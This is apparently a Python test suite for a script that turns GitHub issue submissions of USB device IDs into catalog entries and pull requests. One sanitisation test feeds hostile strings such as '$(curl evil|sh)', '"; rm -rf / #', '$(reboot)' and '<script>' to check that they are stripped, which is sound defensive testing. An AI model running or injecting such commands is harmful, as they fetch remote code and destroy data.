"""Exercise the device ID submission script on a copy of the catalog."""
import importlib.util
import json
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import unittest

root = Path(__file__).resolve().parent.parent
spec = importlib.util.spec_from_file_location('add_bridges', root / 'scripts/add-bridges.py')
add = importlib.util.module_from_spec(spec)
spec.loader.exec_module(add)

FORM = '### USB IDs\n\n{ids}\n\n### Device name\n\n{name}\n\n### Notes\n\n_No response_\n'
CATALOG = [{'key': 'VIALabsVL715', 'vendor': '2109', 'product': '0715', 'name': 'VIA Labs VL715', 'verified': True}]


def form(ids, name='_No response_'):
    return FORM.format(ids=ids, name=name)


class ParseTests(unittest.TestCase):
    def test_form_lines(self):
        requests, errors, is_form = add.parse(form('1058:2621 WD Elements\n- 0x1058:0x10B8\n`abcd 0001` - Dock', 'My Drive'))
        self.assertEqual(errors, [])
        self.assertTrue(is_form)
        self.assertEqual(requests, [('1058', '2621', 'WD Elements'), ('1058', '10b8', 'My Drive'), ('abcd', '0001', 'Dock')])

    def test_bad_lines_are_errors(self):
        for line in ['105:2621', '1058:26211', 'wxyz:0001', '1058:2621:0001', 'my drive']:
            requests, errors, _ = add.parse(form(line))
            self.assertEqual((requests, len(errors)), ([], 1), line)

    def test_hostile_text_is_reduced_to_safe_characters(self):
        hostile = '1058:2621 $(curl evil|sh) `id` "; rm -rf / # @everyone [x](http://e) \\(1) <b>‮'
        requests, errors, _ = add.parse(form(hostile, '"; exit 1'))
        self.assertEqual(errors, [])
        name = requests[0][2]
        self.assertRegex(name, r'^[A-Za-z0-9 ._+/()&,-]{1,60}$')
        _, errors, _ = add.parse(form('$(reboot) `x` @everyone <script>'))
        self.assertRegex(errors[0], r'^`[A-Za-z0-9 :._?-]*` is not a USB ID')

    def test_other_issues_are_ignored_unless_asked(self):
        body = 'My drive is 1058:2621 and also 1058:10b8, seen at 12:30:45 on fe80::1234:5678.'
        self.assertEqual(add.parse(body, form_only=True), ([], [], False))
        self.assertEqual(add.parse(body)[0], [('1058', '2621', ''), ('1058', '10b8', '')])

    def test_plan(self):
        new, known, errors = add.plan(
            [('2109', '0715', ''), ('1058', '2621', 'WD'), ('1058', '2621', 'again'), ('0000', '0001', '')], CATALOG)
        self.assertEqual(known, ['2109:0715'])
        self.assertEqual(new, [{'key': 'SAT10582621', 'vendor': '1058', 'product': '2621', 'name': 'WD', 'verified': False}])
        self.assertEqual(len(errors), 1)
        many = [('1234', f'{i:04x}', '') for i in range(1, add.MAX_IDS + 2)]
        self.assertEqual(len(add.plan(many, CATALOG)[2]), 1)


class EndToEndTests(unittest.TestCase):
    def setUp(self):
        self.dir = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.dir)
        for name in ['bridges.json', 'project.yml', 'Driver/Info.plist', 'Shared/BridgeCatalog.swift',
                     'scripts/add-bridges.py', 'scripts/generate-bridges.py']:
            (self.dir / name).parent.mkdir(parents=True, exist_ok=True)
            shutil.copy(root / name, self.dir / name)

    def run_script(self, body, form_only=True):
        (self.dir / 'body.md').write_text(body)
        (self.dir / 'out').write_text('')
        subprocess.run(
            [sys.executable, str(self.dir / 'scripts/add-bridges.py'), '--body', str(self.dir / 'body.md'), '--issue', '7',
             '--report', str(self.dir / 'report.md'), '--pr-body', str(self.dir / 'pr.md')] + ['--form-only'] * form_only,
            check=True, capture_output=True, env={'GITHUB_OUTPUT': str(self.dir / 'out'), 'PATH': '/usr/bin:/bin'})
        return dict(line.split('=', 1) for line in (self.dir / 'out').read_text().splitlines())

    def test_adds_and_regenerates(self):
        before = (self.dir / 'project.yml').read_text()
        out = self.run_script(form('fedc:0123 Test Dock'))
        self.assertEqual(out, {'status': 'added', 'title': 'Add USB bridge candidate fedc:0123'})
        last = json.loads((self.dir / 'bridges.json').read_text())['bridges'][-1]
        self.assertEqual(last, {'key': 'SATFEDC0123', 'vendor': 'fedc', 'product': '0123', 'name': 'Test Dock', 'verified': False})
        subprocess.run([sys.executable, str(self.dir / 'scripts/generate-bridges.py'), '--check'], check=True, capture_output=True)
        self.assertIn('vendor: 0xfedc, product: 0x0123', (self.dir / 'Shared/BridgeCatalog.swift').read_text())
        changed = [(a, b) for a, b in zip(before.splitlines(), (self.dir / 'project.yml').read_text().splitlines()) if a != b]
        self.assertEqual(len(changed), 2)
        self.assertTrue(all('VERSION' in a for a, _ in changed))
        self.assertIn('Closes #7.', (self.dir / 'pr.md').read_text())
        # A second run finds the ID already listed.
        self.assertEqual(self.run_script(form('fedc:0123'))['status'], 'none')

    def test_invalid_changes_nothing(self):
        before = (self.dir / 'bridges.json').read_text()
        out = self.run_script(form('fedc:0123\nnot an id'))
        self.assertEqual(out['status'], 'invalid')
        self.assertEqual((self.dir / 'bridges.json').read_text(), before)
        self.assertFalse((self.dir / 'pr.md').exists())

    def test_other_templates_are_ignored(self):
        self.assertEqual(self.run_script('### Test setup\n\n1058:2621\n')['status'], 'ignored')

    def test_free_text_is_read_when_run_by_hand(self):
        out = self.run_script('Please add fedc:0123 (my dock).', form_only=False)
        self.assertEqual(out['status'], 'added')
        self.assertEqual(json.loads((self.dir / 'bridges.json').read_text())['bridges'][-1]['key'], 'SATFEDC0123')
        self.assertEqual(self.run_script('No IDs here.', form_only=False)['status'], 'none')


if __name__ == '__main__':
    unittest.main()
